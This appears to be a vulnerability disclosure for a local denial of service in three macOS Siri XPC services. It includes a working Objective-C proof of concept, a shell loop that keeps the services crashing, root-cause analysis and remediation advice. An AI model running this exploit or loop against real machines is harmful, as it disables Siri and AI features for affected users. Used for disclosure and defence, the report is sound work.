# Siri Service Denial of Service via Unprivileged XPC Messages

## Summary

Three Siri-related system services crash immediately upon receiving any XPC message from an unprivileged process. No specific message format, entitlement, or authentication is required — an empty XPC dictionary triggers the crash. The services restart via launchd but can be crashed again immediately, enabling sustained denial of service against Siri functionality.

The affected services are:
- `com.apple.siriinferenced`
- `com.apple.siri.context.service`
- `com.apple.siriknowledged`

## Affected Products

- macOS 26.3.2 (25D2140) — MacBook Neo (Mac17,5, A18 Pro / t8140)
- macOS 26.3.1 (25D2128) — MacBook Air M5 (T8142) (confirmed by autonomous research loop)
- Likely all macOS 26 systems

## Reproduction

### Environment

- Any Mac running macOS 26
- Unprivileged user account, no entitlements needed

### Proof of Concept

Save as `siri_crash.m`:

```objc
#import <Foundation/Foundation.h>
#include <xpc/xpc.h>

int main(int argc, char **argv) {
    const char *services[] = {
        "com.apple.siriinferenced",
        "com.apple.siri.context.service",
        "com.apple.siriknowledged",
        NULL
    };

    for (int i = 0; services[i]; i++) {
        xpc_connection_t conn = xpc_connection_create_mach_service(
            services[i], NULL, 0);
        xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
        xpc_connection_resume(conn);

        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_object_t reply = xpc_connection_send_message_with_reply_sync(
            conn, msg);

        if (reply == XPC_ERROR_CONNECTION_INTERRUPTED) {
            printf("[CRASH] %s — CONNECTION_INTERRUPTED\n", services[i]);
        } else {
            printf("[OK]    %s — did not crash\n", services[i]);
        }
        xpc_connection_cancel(conn);
    }
    return 0;
}
```

Compile and run:
```bash
clang -framework Foundation -o siri_crash siri_crash.m
./siri_crash
```

Expected output:
```
[CRASH] com.apple.siriinferenced — CONNECTION_INTERRUPTED
[CRASH] com.apple.siri.context.service — CONNECTION_INTERRUPTED
[CRASH] com.apple.siriknowledged — CONNECTION_INTERRUPTED
```

### Sustained DoS

```bash
# Crash all three services in a loop
while true; do ./siri_crash; sleep 0.1; done
```

launchd restarts the services, but they crash again on the next message. There is no launchd throttle preventing rapid re-crashing.

## Root Cause

The three services accept XPC connections from any Mach service client without authentication. Upon receiving a message (even an empty dictionary), they crash — likely due to an unhandled nil/missing key dereference in their XPC message dispatch handler. The services do not validate the sender's entitlements before attempting to process the message.

Crash reports confirm the crashes occur within the service processes, not in the client.

## Impact

- **Siri functionality:** All three services support Siri inference, context, and knowledge. Sustained crashing prevents Siri from functioning.
- **Apple Intelligence:** siriinferenced is part of the Apple Intelligence pipeline. Crashing it disrupts AI-powered features.
- **Privileges required:** None
- **User interaction:** None
- **Sustained DoS:** Yes — services restart but can be immediately crashed again
- **CVSS 3.1:** AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L — Score: 4.0 (Medium)

## Suggested Remediation

1. **Validate XPC message contents before processing.** Check for required keys and handle missing keys gracefully.
2. **Authenticate XPC clients.** Require a specific entitlement (e.g., `com.apple.private.siri.client`) before accepting messages.
3. **Add launchd crash throttling.** Configure `ThrottleInterval` or `SuccessfulExit` in the launchd plist to prevent rapid restart-crash cycles.

## Attachments

- `siri_crash.m` — Proof of concept (crashes all 3 services)
- `siri_xpc_crash.m` — Extended PoC with crash report detection
